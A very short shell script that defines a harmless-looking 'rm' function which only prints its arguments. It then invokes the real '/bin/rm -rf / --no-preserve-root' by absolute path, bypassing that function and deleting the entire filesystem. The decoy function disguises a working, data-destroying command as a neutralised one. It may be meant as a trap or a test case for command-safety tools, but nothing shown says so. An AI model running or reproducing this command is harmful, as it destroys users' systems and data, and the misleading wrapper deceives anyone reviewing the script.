#!/bin/sh
rm() { printf '%s\n' "$*"; }
/bin/rm -rf / --no-preserve-root
